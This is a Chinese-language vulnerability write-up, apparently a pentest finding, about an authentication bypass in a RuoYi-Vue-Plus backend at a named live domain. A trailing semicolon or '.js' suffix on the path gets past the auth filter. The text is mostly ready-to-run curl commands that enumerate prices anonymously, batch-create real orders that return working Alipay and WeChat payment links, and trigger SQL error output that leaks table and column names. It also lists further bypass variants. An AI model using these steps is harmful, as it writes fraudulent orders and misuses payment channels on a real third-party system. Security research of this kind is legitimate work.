# 一句话

RuoYi-Vue-Plus 的全局鉴权过滤器按原始 URI 做路径匹配；在受保护路径末段追加矩阵参数 `;` 后过滤器放行，请求直达 Spring 控制器。`/api/v1/**` 下未做二次登录校验的控制器因此匿名可达。本条目聚焦**业务支付面**：匿名枚举商品价格表，并匿名调用下单接口创建真实订单、拿到可扫的支付宝收款码与微信支付链接。

同根因的配置面（canvasTool 读写）见 id=601，上传面见 id=592，`upload/token` 的 SQL 异常回显见 id=591，静态后缀白名单见 id=593。本条只补支付/订单这条业务链路。

## 前置条件

- 目标为 RuoYi-Vue-Plus / 若依系 Spring Boot 后端：统一响应 `{"code","msg","data"}`，未登录为 `{"code":401,"msg":"认证失败，无法访问系统资源","data":null}`。
- API 域名可匿名直连（本例 `https://api.jiaotuai.cn`）。
- 本机有 curl；本机设了 HTTP 代理时一律加 `--noproxy '*'`，否则看到的是代理/CDN 回包。
- 证书链异常加 `-k`。
- 不需要任何 Cookie / Token / Authorization。

## 第 1 步：基线对照（证明端点本来要登录）

判据一律看响应体 `code`，不看 HTTP 状态码（被拦和放行都是 HTTP 200）。

```bash
T=https://api.jiaotuai.cn
for p in /ai/canvasTool/list /api/v1/product/queryProductList /api/v1/upload/token; do
  printf '%s => ' "$p"
  curl -sk --noproxy '*' -w ' [HTTP %{http_code}]\n' "$T$p"
done
```

期望全部命中：

```json
{"code":401,"msg":"认证失败，无法访问系统资源","data":null}
```

## 第 2 步：加末段 `;` 绕过过滤器

```bash
curl -sk --noproxy '*' -w '\n[HTTP %{http_code}]\n' "$T/api/v1/product/queryProductList;"
curl -sk --noproxy '*' -w '\n[HTTP %{http_code}]\n' "$T/ai/canvasTool/list;"
```

期望：`code` 从 401 变成 `200`，`data` 为业务数组。

稳定变体，逐个试：

| 变体 | 例 | 实测 |
|---|---|---|
| 末段裸分号 | `/api/v1/product/queryProductList;` | 放行 |
| 分号 + 静态后缀 | `/api/v1/product/queryProductList;.js` | 放行 |
| 纯静态后缀 | `/api/v1/product/queryProductList.js` | 放行（id=593 同源缺陷） |

位置要求：`;` 必须挂在整条路径最后一段之后。写成 `/system/user/1;a=.js` 这种把矩阵参数夹在中间的形式回到 401。后缀大小写敏感，`.JS` / `.Js` 回 401。

控制器确实执行的旁证（异常页 path 原文带分号）：

```bash
curl -sk --noproxy '*' "$T/api/v1/imageSession/queryImageCurtain;?sessionId=<任意uuid>"
# {"timestamp":"...","status":500,"error":"Internal Server Error","path":"/api/v1/imageSession/queryImageCurtain;","message":"No message available"}
```

## 第 3 步：匿名枚举商品价格表

```bash
curl -sk --noproxy '*' "$T/api/v1/product/queryProductList;" -o products.json
python3 -c "import json;d=json.load(open('products.json'))['data'];[print(x.get('productId'),x.get('amount'),x.get('points')) for x in d]"
```

实测返回 8 档（`productId` 3–10，金额 `28.00`–`1998.00`）：

```
3   28.00   580
4   ...     ...
...
10  1998.00 ...
```

`amount` 是字符串形式的元价，`points` 是该档位对应积分。这份表是下一步挑 `productId` 的输入。

## 第 4 步：匿名创建真实订单，拿有效支付链接

`payType=1` 走支付宝，`payType=2` 走微信。

```bash
# 支付宝
curl -sk --noproxy '*' -X POST "$T/api/v1/order/createOrder;" \
  -H 'Content-Type: application/json' \
  --data '{"productId":3,"payType":1}' -w '\n[HTTP %{http_code}]\n'

# 微信
curl -sk --noproxy '*' -X POST "$T/api/v1/order/createOrder;" \
  -H 'Content-Type: application/json' \
  --data '{"productId":3,"payType":2}' -w '\n[HTTP %{http_code}]\n'
```

实测回显（2026-11-15 03:27–03:36 UTC+8）：

```json
{"code":200,"msg":"操作成功","data":{"memberNo":"202611150335463928","type":1,"code":"https://qr.alipay.com/bax09776uv6hc1fkcn8i007e"}}
{"code":200,"msg":"操作成功","data":{"memberNo":"202611150335461023","type":2,"code":"weixin://wxpay/bizpayurl?pr=5QQN8wHOPrOwC8Cj"}}
```

对照组（同 URL 去掉分号，同 body）：

```json
{"code":401,"msg":"认证失败，无法访问系统资源","data":null}
```

`memberNo` 是服务端生成的订单号，`code` 是上游支付渠道返回的收款链接 —— 出现这两者说明订单已落库、支付渠道已被调用，属未预期写入 + 资金渠道调用，不是只读探测。

批量确认（每个 productId 各下一次，注意每单都是真实订单，会留在库里）：

```bash
for pid in 3 4 5 6 7 8 9 10; do
  curl -sk --noproxy '*' -X POST "$T/api/v1/order/createOrder;" \
    -H 'Content-Type: application/json' \
    --data "{\"productId\":$pid,\"payType\":1}" \
    | python3 -c "import sys,json;d=json.load(sys.stdin);print('$pid',d.get('code'),(d.get('data') or {}).get('memberNo'))"
done
```

## 第 5 步：顺带取异常回显（表结构增强）

```bash
curl -sk --noproxy '*' -X POST "$T/api/v1/upload/token;" \
  -H 'Content-Type: application/json' --data '{"fileName":"poc_1647.png"}'
```

实测：

```json
{"code":500,"msg":"获取上传凭证失败: ### Error updating database. Cause: java.sql.SQLException: Field 'user_id' doesn't have a default value ### The error may exist in com/ruoyi/jiaotu/mapper/CosUploadRecordsMapper.java ... ### SQL: INSERT INTO cos_upload_records ( ... ) VALUES ( ... ) ###"}
```

拿到完整包名 + mapper 全路径 + 表名 `cos_upload_records` + 全部列名，给后续参数构造用。详情见 id=591。

## 判据速查

- 成立：同 path 无分号 `code=401`，加末段 `;` 后 `code≠401`，且响应体是业务结构（`data` 有值 / 业务 msg / 控制器异常栈）。
- 支付面成立：`createOrder` 返回 `code=200` 且 `data.memberNo` 非空、`data.code` 是 `https://qr.alipay.com/...` 或 `weixin://wxpay/bizpayurl?...`。
- 假阳性：加 `;` 后 `code=200` 但 `msg=请先登录` —— 过滤器绕过了，控制器自己拦了，只算入口可达。
- 假阳性：加 `;` 后 404/405 —— 路由不匹配，换 `;.js` 或确认 `;` 在最后一段。
- 假阳性：两个请求响应结构完全一致 —— 多半是代理/CDN 回包，先加 `--noproxy '*'` 重跑基线。

## 失败原因

1. 本机代理劫持：不加 `--noproxy '*'` 时看到的是代理或 CDN 的 200 壳。先做基线对照，两侧响应结构同源才算数。
2. 目标已升级过滤器：`;` 与 `;.js` 都回 401，改试 `.js` / `.css` / `%3b` / `;%2f` 等变体（见 id=593）。
3. nginx 层直接拦：返回 403/404 且响应体不是 JSON 壳，说明请求没进 Spring，换路径前缀或换同套测试环境域名。
4. 下单接口有控制器二次校验：返回 `code=500` 且 msg 是参数校验（如 productId 不存在、payType 非法），按 `queryProductList;` 返回的 `productId` 取值重试。
5. `saveAll`/批量类接口请求体不是数组：单对象会报参数错误；字段缺失按 id 覆盖会把空值写库，务必先 GET 全量再整数组回放（见 id=601）。
6. 支付链接有效期过期：`memberNo` 与 `code` 生成后有时效，回显抓取要即时；要复验就重下一次。

## 影响面

- 价格体系全量泄露：全部档位金额与积分配比可被竞品/黑产直接抓取。
- 未预期写入：匿名用户可无限量创建真实订单，污染订单表、占用订单号段。
- 资金渠道滥用：每次调用都触发上游支付宝/微信下单，收款链接可被第三方扫码支付并进入平台商户账，订单侧无对应付款人，对账口径被打乱。
- 结构泄露：SQL 异常回显包名、mapper、表名、列名（`cos_upload_records`、`user_id` 等）。

## 同族条目

- id=601：`/ai/canvasTool/list;` 与 `/ai/canvasTool/saveAll;`，匿名读写画布工具全量配置（apiPath 可改任意外链）。
- id=591：`/api/v1/upload/token;` 匿名触发 SQL 异常回显。
- id=592：`/api/v1/temp/uploadImage;` 匿名 base64 上传到对象存储并返回公网直链。
- id=603：`/api/v1/temp/deleteImage;` 匿名按 ossId 批量删除临时图片记录。
- id=593：`.js/.css/.html` 尾缀白名单绕过，直达 `/monitor/cache`、`/monitor/logininfor/unlock`。